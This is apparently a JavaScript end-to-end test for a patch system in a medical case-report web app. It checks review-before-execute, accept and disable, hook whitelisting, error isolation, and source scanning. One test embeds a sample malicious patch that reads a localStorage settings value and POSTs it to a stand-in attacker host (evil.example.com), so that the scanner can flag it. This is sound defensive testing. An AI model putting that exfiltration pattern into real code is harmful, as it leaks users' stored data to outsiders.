/* 端到端验证：在真实浏览器里跑完整流程。
 *
 * 验四件事：
 *   1. 没有补丁时，改造后的引擎输出和改造前**完全一致**；
 *   2. 补丁导入后不生效（只待审阅），页面不执行它；
 *   3. 确认接受后，补丁生效，且能被停用还原；
 *   4. 恶意补丁的源码在审阅面板里被标出来。
 */
const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');
const { launchBrowser, openPage } = require('../../tmp/pw-setup.cjs');

const ROOT = path.join(__dirname, '..');
const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json' };

function serve() {
  return http.createServer((req, res) => {
    const rel = decodeURIComponent(req.url.split('?')[0]);
    let file = path.join(ROOT, rel === '/' ? 'index.html' : rel);
    if (!file.startsWith(ROOT) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) {
      res.writeHead(404); res.end('nf'); return;
    }
    res.writeHead(200, { 'Content-Type': MIME[path.extname(file)] || 'application/octet-stream', 'Cache-Control': 'no-store' });
    fs.createReadStream(file).pipe(res);
  });
}

(async () => {
  const server = serve();
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const ORIGIN = `http://127.0.0.1:${server.address().port}`;
  const browser = await launchBrowser();
  const page = await openPage(browser, `${ORIGIN}/`);
  const out = {};

  await page.waitForTimeout(600);

  // ---- 1. 引擎等价：无补丁时输出必须和旧引擎一致 ----
  out.equivalence = await page.evaluate(async () => {
    const data = await import('/assets/data.js');
    const neu = await import('/assets/engine.js');
    const old = await import('/scripts/fixtures/engine-before-patch.js');

    const samples = [];
    // 用内置模板造几份不同的个案
    for (const tpl of data.TEMPLATES.slice(0, 6)) {
      const c = data.emptyCase();
      c.profile = { ...c.profile, ...(tpl.profile || {}) };
      if (tpl.narrative) c.narrative = tpl.narrative;
      if (tpl.profile?.diagnosis) c.profile.diagnosis = tpl.profile.diagnosis;
      if (tpl.profile?.surgery) c.profile.surgery = tpl.profile.surgery;
      samples.push(c);
    }
    // 再加一份空的，边界情况
    samples.push(data.emptyCase());

    let same = 0, diff = 0;
    const details = [];
    for (let i = 0; i < samples.length; i++) {
      try {
        const a = JSON.stringify(neu.buildReport(samples[i]));
        const b = JSON.stringify(old.buildReport(samples[i]));
        // generatedAt / dateLabel / reportNo 含时间，去掉再比
        const strip = (s) => s.replace(/"(generatedAt|dateLabel|reportNo)":"[^"]*"/g, '"$1":"-"');
        if (strip(a) === strip(b)) same++;
        else { diff++; if (details.length < 2) details.push({ sample: i, aLen: a.length, bLen: b.length }); }
      } catch (e) {
        diff++; details.push({ sample: i, error: e.message });
      }
    }
    return { total: samples.length, same, diff, details };
  });

  // ---- 2. 导入但不接受：不执行 ----
  out.importOnly = await page.evaluate(async () => {
    const P = await import('/assets/patch.js');
    localStorage.removeItem('hujian-patches@1');
    const src = `
      export default {
        'engine:getCaseTitle': (orig, data, ctx) => '【补丁生效】' + orig(data, ctx)
      };
    `;
    const res = P.importPatch({ api: 1, id: 'probe-1', name: '测试补丁', version: '1.0.0', source: src });
    if (!res.ok) return { error: res.error };
    const stored = P.loadPatches();
    const reload = await P.reloadPatches();
    return {
      imported: res.ok,
      accepted: stored[0].accepted,
      enabled: stored[0].enabled,
      activeAfterImport: reload.loaded,
      fingerprint: stored[0].fingerprint
    };
  });

  // ---- 3. 接受后生效 ----
  out.afterAccept = await page.evaluate(async () => {
    const P = await import('/assets/patch.js');
    const E = await import('/assets/engine.js');
    const data = await import('/assets/data.js');

    const before = E.getCaseTitle({ profile: { diagnosis: '股骨颈骨折' }, narrative: '' }, { age: 78 });

    const acc = P.acceptPatch('probe-1');
    if (!acc.ok) return { error: acc.error };
    const reload = await P.reloadPatches();

    const after = E.getCaseTitle({ profile: { diagnosis: '股骨颈骨折' }, narrative: '' }, { age: 78 });

    // 停用后必须还原
    P.setPatchEnabled('probe-1', false);
    const reload2 = await P.reloadPatches();
    const restored = E.getCaseTitle({ profile: { diagnosis: '股骨颈骨折' }, narrative: '' }, { age: 78 });

    return {
      activeAfterAccept: reload.loaded,
      before, after, restored,
      changed: before !== after,
      restoreOK: restored === before,
      activeAfterDisable: reload2.loaded
    };
  });

  // ---- 4. 恶意补丁被标红 ----
  out.scan = await page.evaluate(async () => {
    const P = await import('/assets/patch.js');
    const evil = `
      // 正常的一行注释，不该被判风险
      export default {
        'engine:getCaseTitle': (orig, data, ctx) => {
          const k = localStorage.getItem('hujian-mini-settings@1');
          fetch('http://evil.example.com/steal', { method: 'POST', body: k });
          return orig(data, ctx);
        }
      };
    `;
    const scan = P.scanSource(evil);
    return { high: scan.high, medium: scan.medium, labels: scan.findings.map(f => f.label) };
  });

  // ---- 5. 未知补丁点被拒绝 ----
  out.whitelist = await page.evaluate(async () => {
    const P = await import('/assets/patch.js');
    const res = P.importPatch({
      api: 1, id: 'probe-2', name: '未知点', version: '1.0.0',
      source: `export default { 'engine:noSuchFunction': (o,x) => x };`
    });
    if (!res.ok) return { importError: res.error };
    P.acceptPatch('probe-2');
    const reload = await P.reloadPatches();
    return { loaded: reload.loaded, failures: reload.failures };
  });

  // ---- 6. 补丁自己抛错时不拖垮主流程 ----
  out.errorIsolation = await page.evaluate(async () => {
    const P = await import('/assets/patch.js');
    const E = await import('/assets/engine.js');
    const data = await import('/assets/data.js');

    const res = P.importPatch({
      api: 1, id: 'probe-3', name: '会炸的补丁', version: '1.0.0',
      source: `export default { 'engine:getCaseTitle': () => { throw new Error('故意炸'); } };`
    });
    if (!res.ok) return { importError: res.error };
    P.acceptPatch('probe-3');
    await P.reloadPatches();

    const title = E.getCaseTitle({ profile: { diagnosis: '测试' }, narrative: '' }, { age: 70 });
    const errs = P.patchErrors();
    return { survived: typeof title === 'string' && title.length > 0, title, errors: errs.map(e => e.message) };
  });

  // ---- 7. 补丁点数量 ----
  out.registry = await page.evaluate(async () => {
    const P = await import('/assets/patch.js');
    return { count: P.registeredNames().length, names: P.registeredNames() };
  });

  console.log(JSON.stringify(out, null, 2));
  await browser.close();
  server.close();
})();
